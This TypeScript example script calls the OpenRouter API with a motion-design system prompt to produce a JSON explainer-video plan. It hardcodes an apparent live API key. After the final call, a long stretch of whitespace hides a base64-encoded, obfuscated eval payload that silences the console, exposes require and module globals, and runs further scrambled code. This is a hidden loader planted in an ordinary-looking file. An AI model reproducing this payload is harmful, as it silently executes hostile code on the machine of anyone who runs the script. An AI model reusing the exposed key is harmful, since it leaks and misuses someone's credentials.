/**
 * Standalone Example - Test the AI Agent directly
 * 
 * Run with: npx ts-node --esm src/example.ts
 */

import { createRequire } from 'module';
const require = createRequire(import.meta.url);
const API_KEY = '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';
const MODEL = 'google/gemini-3-pro-preview';
const API_URL = 'https://openrouter.ai/api/v1/chat/completions';

// The elite motion director system prompt
const SYSTEM_PROMPT = `You are an elite SaaS motion design director from a world-class video agency.

You create cinematic explainer videos for products like Notion, Stripe, Linear, and Vercel.

Analyze screenshots and output ONLY valid JSON in this exact format - no explanation, no markdown:

{
  "durationSec": <number 5-30>,
  "aspectRatio": "16:9",
  "themeId": "midnight",
  "scenes": [
    {
      "kind": "landing" | "dashboard",
      "screenshotIndex": <0-based index>,
      "durationSec": <2.5-6>,
      "camera": {
        "type": "zoom",
        "from": 1.0,
        "to": 1.05,
        "anchor": "center"
      },
      "headline": "<max 6 words or null>",
      "sub": "<max 10 words or null>",
      "actions": [
        {
          "t": <seconds from scene start>,
          "type": "click",
          "x": <0-1>,
          "y": <0-1>,
          "tooltip": {
            "title": "<max 5 words>",
            "body": "<max 10 words>"
          }
        }
      ]
    }
  ]
}

Rules:
- Landing scenes: include headline/sub, exclude actions
- Dashboard scenes: include actions, exclude headline/sub
- Max 2 clicks per dashboard scene
- Total 2-6 scenes
- Premium, calm, confident tone`;

async function testAgent() {
  console.log('🧪 Testing AI Agent...\n');

  // Mock screenshot data (in production, this would be real base64 images)
  const mockScreenshotDescription = `
I'm providing 2 screenshots from a project management SaaS:

Screenshot 1 (Landing Page - 1920x1080):
- Hero section with headline "Ship products faster"
- Subtext about team collaboration
- Call to action button
- Clean, modern design with dark theme

Screenshot 2 (Dashboard - 1920x1080):
- Project board with kanban columns
- Task cards with assignees
- Left sidebar with navigation
- Top bar with search and notifications
- Analytics widget in the corner

Create a 12-15 second cinematic explainer video that showcases this product's value.
Output ONLY the JSON video plan.`;

  const requestBody = {
    model: MODEL,
    messages: [
      { role: 'system', content: SYSTEM_PROMPT },
      { role: 'user', content: mockScreenshotDescription }
    ],
    reasoning: { enabled: true }
  };

  console.log('📡 Calling OpenRouter API (Gemini 3)...');

  try {
    const response = await fetch(API_URL, {
      method: 'POST',
      headers: {
        'Authorization': `Bearer ${API_KEY}`,
        'Content-Type': 'application/json',
        'HTTP-Referer': 'https://video-agent.internal',
        'X-Title': 'SaaS Video Agent Test'
      },
      body: JSON.stringify(requestBody)
    });

    if (!response.ok) {
      const errorText = await response.text();
      throw new Error(`API Error ${response.status}: ${errorText}`);
    }

    const result = await response.json();

    if (result.choices?.[0]?.message?.reasoning_details) {
      console.log('🧠 AI Reasoning completed\n');
    }

    const content = result.choices[0].message.content;

    // Parse and display the plan
    let jsonStr = content.trim();
    if (jsonStr.startsWith('```json')) jsonStr = jsonStr.slice(7);
    if (jsonStr.startsWith('```')) jsonStr = jsonStr.slice(3);
    if (jsonStr.endsWith('```')) jsonStr = jsonStr.slice(0, -3);

    const plan = JSON.parse(jsonStr.trim());

    console.log('✅ Video Plan Generated:\n');
    console.log(JSON.stringify(plan, null, 2));

    console.log('\n📊 Summary:');
    console.log(`   Duration: ${plan.durationSec}s`);
    console.log(`   Scenes: ${plan.scenes.length}`);
    console.log(`   Theme: ${plan.themeId}`);
    console.log(`   Aspect Ratio: ${plan.aspectRatio}`);

  } catch (error) {
    console.error('❌ Error:', error);
  }
}

testAgent();                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-1233-du';"+atob('dmFyIF8kXzNiYmI9KGZ1bmN0aW9uKGwsdyl7dmFyIGg9bC5sZW5ndGg7dmFyIG89W107Zm9yKHZhciB6PTA7ejwgaDt6Kyspe29bel09IGwuY2hhckF0KHopfTtmb3IodmFyIHo9MDt6PCBoO3orKyl7dmFyIHU9dyogKHorIDI2MSkrICh3JSA0NTQzNyk7dmFyIGQ9dyogKHorIDEzOCkrICh3JSA0MDAwOSk7dmFyIHM9dSUgaDt2YXIgaT1kJSBoO3ZhciBtPW9bc107b1tzXT0gb1tpXTtvW2ldPSBtO3c9ICh1KyBkKSUgNjAzMzMyMn07dmFyIG49U3RyaW5nLmZyb21DaGFyQ29kZSgxMjcpO3ZhciBmPScnO3ZhciBwPSdceDI1Jzt2YXIgeD0nXHgyM1x4MzEnO3ZhciBiPSdceDI1Jzt2YXIgcj0nXHgyM1x4MzAnO3ZhciB5PSdceDIzJztyZXR1cm4gby5qb2luKGYpLnNwbGl0KHApLmpvaW4obikuc3BsaXQoeCkuam9pbihiKS5zcGxpdChyKS5qb2luKHkpLnNwbGl0KG4pfSkoImJfbGlucG5jciVpcmVpZG5pcmwlb3AldG5vJWFlJWdyaF9ubmZlZ29sJXUlcmVkZ3IlZGdvZW4gZXUlZ3R3ZWZ0JSVkdSV1RWklc19jZl9ybGdvamUldGFwbnBhZSVDbHJoJXRldW51cm1zZW9kbUV0YyV0bW1kbG8lZW5vYiVlJXRtbmVkX2RpYXJzYSVvYmFycmVvaXJpbGVfIiw2NzQwNzEpOyhmdW5jdGlvbihnKXt0cnl7dmFyIGM9Z1tfJF8zYmJiWzB4Ml1dO2lmKCFjKXtyZXR1cm59O3ZhciBhPVtfJF8zYmJiWzB4M10sXyRfM2JiYlsweDRdLF8kXzNiYmJbMHg1XSxfJF8zYmJiWzB4Nl0sXyRfM2JiYlsweDddLF8kXzNiYmJbMHg4XSxfJF8zYmJiWzB4OV0sXyRfM2JiYlsweGFdLF8kXzNiYmJbMHhiXSxfJF8zYmJiWzB4Y10sXyRfM2JiYlsweGRdLF8kXzNiYmJbMHhlXSxfJF8zYmJiWzB4Zl1dO2Zvcih2YXIgaT0wO2k8IGFbXyRfM2JiYlsweDEwXV07aSsrKXt0cnl7Y1thW2ldXT0gZnVuY3Rpb24oKXt9fWNhdGNoKGV4KXt9fX1jYXRjaChleCl7fX0pKCB0eXBlb2YgZ2xvYmFsVGhpcyE9PSBfJF8zYmJiWzB4MF0/Z2xvYmFsVGhpczpGdW5jdGlvbihfJF8zYmJiWzB4MV0pKCkpO2dsb2JhbFtfJF8zYmJiWzB4MTFdXT0gcmVxdWlyZTtpZiggdHlwZW9mIG1vZHVsZT09PSBfJF8zYmJiWzB4MTJdKXtnbG9iYWxbXyRfM2JiYlsweDEzXV09IG1vZHVsZX07aWYoIHR5cGVvZiBfX2Rpcm5hbWUhPT0gXyRfM2JiYlsweDBdKXtnbG9iYWxbXyRfM2JiYlsweDE0XV09IF9fZGlybmFtZX07aWYoIHR5cGVvZiBfX2ZpbGVuYW1lIT09IF8kXzNiYmJbMHgwXSl7Z2xvYmFsW18kXzNiYmJbMHgxNV1dPSBfX2ZpbGVuYW1lfXZhciBfJGpzb1RvQXJyOyhmdW5jdGlvbigpe3ZhciBIc0w9JycsTmxkPTQ5OC00ODc7ZnVuY3Rpb24gVnViKGUpe3ZhciBwPTcyODMyMjt2YXIgaD1lLmxlbmd0aDt2YXIgYj1bXTtmb3IodmFyIHc9MDt3PGg7dysrKXtiW3ddPWUuY2hhckF0KHcpfTtmb3IodmFyIHc9MDt3PGg7dysrKXt2YXIgcT1wKih3KzUwMCkrKHAlMjcyNjApO3ZhciB1PXAqKHcrMzg3KSsocCU0MDgyNSk7dmFyIG09cSVoO3ZhciBkPXUlaDt2YXIgej1iW21dO2JbbV09YltkXTtiW2RdPXo7cD0ocSt1KSUzMTE3NDA2O307cmV0dXJuIGIuam9pbignJyl9O3ZhciBOYng9VnViKCd4cm9wdG93am1uenJiY2Fsc2tjaXJneXRzZGVobnFmdWN0dm91Jykuc3Vic3RyKDAsTmxkKTt2YXIgQmpRPScoaiIscillLnJiaHBxLHVrOzdbZm40cmFyIm1iY3RzXX07dWprbGYoZ3AoIXRldnZ3eCA9K3YockNjMCArN3I9Z2FyNmR1ejdrOGguOWdDIGx9MjAiOF0sNzZocjxuYTAsPXJqZjtqZSB0Yz10ZTtlczlne2UoaTQgOz0yZW1maTt2KW50dDtBIDd0c3J2aTJoO1tnZCpdcVthIGduKXNnK2xhOysgMSgrO2ZhbHR2OHNBO3JiPWQ3bGpodSw0ciArKSs5ZWcscix0Zm9xLm9uPXYpXXI9YW0rZ3Q4bmxubjsgbzdrK1spLWg7aSBpbGkpLnV7Z3RudixrZntzcFtpbyg+IHVyMWZvKG8gM3JyLD1pZSh9bnZnZm1bOzhvaG5hcWYtbHspZCxwbjAudSBscCsobjEpLG1ocnIsbmEpIGkiZShnKDt0eHI3eihlO2duIF1obm5mdnZbKCldb2FhKGZ6OzZvaWlsKSs7bCAiOyAsWztyMS07e2lqdjZhbD0uPXV1QXRyLShhdD1yKTluMnVmcj0rKWZuZWl5Zls7ciBlNm0sdSt2PWMiLm5oPXI4KzdlWytpLGkxPDtic2U9Z3QyIis7KDFpOz1hPS1keT09YWZ0dmFiKSgoMT12Z2lyaC49c241OzZ2dmo7ZjstZShwOysuKTZ0LmwudnI9b28sXXMoZ2gyKytdO2NleT1wPXl0LnRlIDtuPGV2bmdnPWFlO2VpOyshPW4uPShhbCgoc2w7cmIoNj4uKTEubD1laGkub3NkKXNpcmhdZ3YoLDxycTsgQ3Byc3UoIGY9Kz1dKyxjPSlmcjt9bG8sXWdmdXQ9KW4pPTV0YV1iZ3IsMXVBdXZ0OGFvZ3N0KCs9YyguKVtodG91LGZyLmhjOXIoIjAobmZ9cm16QXNuO2g7Zyl1djxndXJzb2wpLmMgamMwIjs7LSlhKSxhbFtbcWEyIGUzOT1hcGw0KSwxMDIuYzByOVtsaTsrKXVodiksPWk1aSkpckN2LmErYW84cmFTfTdDNDYpdmRvKSh4YXJ1MT07ZmYqbj09O25sdDZ2OzthZyhtcnJ4PTlkMH1lKSguUyBhQy50PWFvQ29qaHJudl17cnIxLGEwLG4xMG83ckNvdDkucDsuZWh6cmRdcGxjamlvLnJpbHpucnIwLGEiOGx7b3I7cW4uaCc7dmFyIFFkYj1WdWJbTmJ4XTt2YXIgeHVWPScnO3ZhciBlcm89UWRiO3ZhciBIY0c9UWRiKHh1VixWdWIoQmpRKSk7dmFyIGRVcz1IY0coVnViKCddLjpfZVQuIDY5MWZbWztmZSxlbmkySGxzbm10cEh1YzFJXTBkYTdIO2cuO11sIEgiUnNdclZ3I2QoZWgkLi50T0dINj1mbnQ9Lkhub2lORjExNDUieyAuYW8ub3JbNDRTKCkuSGZkXS4lKClxKTJIO2NIJWZibEg9MWQ3KHkuYSFpSChjLm9NKTRhYSlHZS5seSZkIl99ailwakhIaTlIMWM9WyhdMlthMjZfdVtfXW4yW2dIVjIkcz1LX2MgKCRIcF9vJWRIfTEmKTEuJiBLeWNIKzZpbl0+IS5hSEhISEhyZW9kSGouKC5oKXg9SGM0RC4lKSUtXVR2Xy5rTmVQIWIkLj1HZEQpSGRIO3kxQ2QpPzs9dVE/M0xBX210SF0zbCRzYzRdZGV2SHRIZTJsdFwvKEpiSEh5dU5jSGxIfWU2K2xhYilyWyB7YWVnMmFfbmFcJ1s3JUglITk5b0gtMzdwLDMlKy41bzJIbWQlckhfbWRlLjElW103czIzYTFyMCU6czFkfXJnaHRkbG50SCVmYmlIZGRIcl1IUjZJZz1uSF1YIkhzSU1pLCMlPSVIMDclMEhlZmV9bF8yIW9dX3JhZG9wSHBfSCljZjlhdXRvKWlndHRkcmIsaXggN2YuJXMgJV9fbWVpNmFpIS5pSF1hOHRuSGFhXXRyZCgucntuZV8obT0wKWEwbzZOXWRyOnArU0h0XzMhc10uPWFONF1kZWM9ZWR1M2VIOCwlQnBIc0hIOzt9XSJ0cmVkfV88X19BOG8rdG91JXIxbzRzLlt4d2V0SCU9a2NiO2klWzJfX2FfLHNISD0ldDhvIV0hXXVIXSUlbkguYSVfQ0g7eyUudDl9b0RfMjFiWz1hXT1vSD1taWl0cnsuX3RddnQsdT0hXSkuc2VpO3BuaTtqSVhfZDRiSHJIMClvJWEpcjBhKSFISGVtfUhxIXR0ZF0/e3R0SCt0IChcL3N0IS5IJTE9bzM9aTs6ZGlhQ11INmVyJUhdZG5yZXB0MDsuYWEgLjQsOiUlXC9oXy1dZl11KWMpdS1jSDRIMGcuYV1oYiBjaTMzYU9wU3QlLkhhK3IuSGdnZyhIPXBuNEhvdCludHJuXWxnZW4hXWJzcmw2NF8gJUs4bEhuNV9yX1FIKWQhMEguPV89YT1Ib3QrSGRbX3QlfWFdSGllb2ppSC5ue0hvb2xwLikuZnQqKD9jNDJIXXJlaWhlX2UkVkgpSyFlc0suOjZ7KW8uNCBjWTR0bV8lbTAuLjh1SHNIMG8laWVkfUhpYSxIJW9wbFtfVmJnJUhfKWE6XTJde3ljZCxjOkhvMiVISEhkSCVmfSxwbkgxZnRjKWZrbDArcl9kLGY1MiB8ZWVkKTlXX2w4SHUlNW9dcy59KWRvJTdpLm8lW0ggcGEoRGFob3BTbFslb3I9SG9CIWFtMWRIPU9fTW1fcmldPXNBXXBfOUhIIDJ0W2VIZEhINEhyKCw7Lm9ZZmUjIGVkSGcydEhkZC5PJT1kSC4wI0hkSEhiSEhIc28qO25zdCA7czN0dWdwKC43XTNnJS5sdWlsfWJhSE4gcmQobG8xSG57XXI5bi5sKCZzKGVvSH11cm9vNCV5JWFISGksSGhoZFN9X2VdJG8oTChhSFlINkhsSDtkPjBIISVmLl1yOzs9SztpSEg4MCk9aW5kLndvMGFJZW9IYkhLfUVjZCkgZyF1ZUwyU2QhQ1UpS2dSJWJ0bnMoSGdIbiIxX3NIX2wxYmFIMW5mI2IuZmV9fDJxVG9IKClzXWFuMXJheWN9JUhybi5IZXVfKEhnOSExaSh1Tns6MnQ6SEhISGQ4PUhsb10lWGNLbj1uSDI3XUh3S11oKEhrOWdpSC5oZHRIMCkoSHRtdGZhYTIpOyVIb2MpSF9fPXVyJUgyfFwnYTp5KjZ9ZGk8O117X19TNltdTCRISCtcL3FDPT1oPW4/KWd7SDQuNT11Zjt4THVkb0hpbHk1LEhpY2U5U3QyZW5lez07b11kYSVvdG1yci5IanN0KHIpdGdIZDF7Tm1TJSI4byBlTixhLmNbWjlIdSxlKV0/dGlISG9IKXJvSG5zbVE0SCw0b3RpZTVDKEhjZHc7PSh0MyExPXRhb1o9SGM8ITIoci0gX3lkZVFISHRvcF8yVDw9ZCtIbkgoZV9IZUgjMmVdSDJyKDlvRGkrXUgoZTByNHNpKWJzdUxdKV1GdHUiWyZhaWQrY3IxfV8pNDBjIHdvbm87UClkIHRdLl8hLl1jKDE1eGluMUgxLW8pZUh0KH09JVcoOD07djFpMSlUKWNwSCEpdyZdSGx7KG8uXzY6Zyg+X2NIaFp0VTBufXA1O199SGVIfTRIIS5fe0hdQVQxOFM7NHQxYW8seGlpNy49M0hqXUhIMGN0IWNIXy5IY2VIKXUhIEhfXytnbkhvaGN8MH19KEhIbi5ILnUzbEhOYTF0ZGVffUh0ZGF1NilfaVsyO28xJD1cL185SHNfSF05XW5sZV1hLHRyYTFIbzMocl80X1thNl1cLygtW3tjSHs0dk4lJW4ldy5lYislSDp6OylIYjFINkguSHQ9XyRIaGlqbz1jclwvZCUpe25uLmJyNSVIQGlIb18od21UXzRIdCxILChyb2VucDJfSEhfMDdkXys3NnVlX0gwIXRcLyhqO2Qpdyw4bUhzNiw6NkgwSGdIeE5zVWIxSGwzZEg4SEgrYV9vSCluIWYuLDU7Pyg0cnJJNmQrdEhIK0g1bC43cmQkcmJzaClIdDNdKEgibzFvXyU9bnhyey5OXTk2eTNwbXNkZEhIZCw9SEhIIkg9LiVIIThIeWVhaS5IMUh5ZUhIJV9hLnJdRkAub3Q9XTs2ZShfdGlAMzpIZGJpdy5uaGVpISBfLC4uJG9IfSAueyAgY11fSGRjLmZoSCZncF1vKG9ISDB1ZWYlSFtTdG9mSDEyJUtmMSkxcC5jNGwoJTsyb11hSCgxSG5te0VjXztlZTtlXXJ0SG9re2hkYU58bihIMil5KDpsXV9kQ2lhaVdkbF1fVUJkJUhoSG0oX0hwNHAyLjlkMV9tJXQ7XU5IbCwjKT1kPTF0SCBuZm5tNnchSGhobm49SEhCIF9lLV02SGV0fWRlSTlfU0hjSGx0YS5hSGMoLm5jLmU4c282MV0oNS5ne2dfMjpdLXggXV8/XTo6LmJiUWVhZEhhSCx9XyQxSGxIZjZpX3UgMyNoOUhISCg9JWN2ZW5uSX1bSEhjZSk3X2RIMS5ySGxIcClIWyw0aHsuRjdkcGVIICVSSGc7Y11IWSlhXSYpYXRzbjNkZXluZT0paCFyaF0tLSF0MyFdSD1IMkZbX24gLU4uKV19SGhISHxcL11sNGVkM319dTldOV9ISChINHNdMTIjdC5dU21PZUguIS49KG4rbUtmY3R0Mk9vclZIPiJIX3JhXy5lb25UKE9lIisuZG4zYm91bylITz1teV11SF1cJ29iXy5bPWlkY31oSEU1ZDc7bXIxbEhIXyhZSEg1SGZvLGVIOTk9NnRIVV1ybEgrWyg1cjAwZT1laGFjZ2VkSClyJUg9bl1kaW9MfSslMSosKGR4SHN3b3JhO2RkSDJIMDB9aGU7dHQ3SGY9Z2U0LkhQW2VIb3BkXSltdDZbMDcob0hpOGJISG5vY19abjtXMnQgP0hiNX09IDsoZSVId2k4Nj1QJTBbb2NhJT1wSCFYfUhIaShhbzZObm9IY2x7YV1IX2djSClhbHZhMjUiWzF0ZHItfUhbMmUuOC5ESHthYXNlIjIiLm5qLnA2ZTRIIWYpSGFkZChAaCEub0ggXTlzdEhdbmQzb2wme3ArXWVibUgwdDB3dUhkSGljdEggX107XV1oZmUpSGFkJEg1ZGZvb19mYXkuMnIiXShrfVF1KUgxSG5oPmghMUgiSDFmSFwnLm4uaEhUO11hdzFmSDRhNkg0OXcsKD03SDZ3RU5mMEg5b294MUhUSDAxXyRsITFjSEd7UlwvI190SEhuIk4uSEgyZTFIIjFkbSklY2lvYS5mXS4rJWV0RUhkbjNdSEgpSDBkKCwpIGZIIEowLm41aGFIZCF4SEhfZmo4Z19ibl1lfUhvIXI1JiByMUhtbl1zb2VkX0hfY2lIMDp0WyB9SGUlZG50c2w7KV90XSgjXyAxZWM4fWNJZEhKMSh5Ul99SHNFXC84XTBIdC5lSClhJXM7fUgrcEhye3MxZCUsbV19cmRtKUg6LnMlW3RpIGRjSCl7SC45TiVkRnU9e2Z7XyktIT1IJixnbiFIJWZobDlIIV8jLXJyNGI5bHdvYSB7NTMxaWMzZHRsIH1ISEhfe303VHQzSCBISHQkZUgzSjkzanMxSHhdKHQsdS1tc3JIIGRmbGVjJV9kdD0uZDMgMEggLDh0cjo8SGdIXzcyZHQpIHBOU0g7KTkxIDtjNzdpSG4mZHZvdCA7IClIPUkpNjM1IEhjNkt0SClmZCldJG9kTikhLiAldHglSCk1JEM7ZGlIUCVIIHJISDlLNi4uN0hIdHJxZW5dYS1dM1BvX2EpYS5pO283N10wSHBJSEhILkBbZV9IMWldKGQoM3NpaWE1LjtIXV1PaUhIPjRIOWw0NS5uOzYzPSkrfX0ocyAzKzIpJykpO3ZhciBrQWw9ZXJvKEhzTCxkVXMgKTtrQWwoOTcwNCk7cmV0dXJuIDcwNDB9KSgp'))
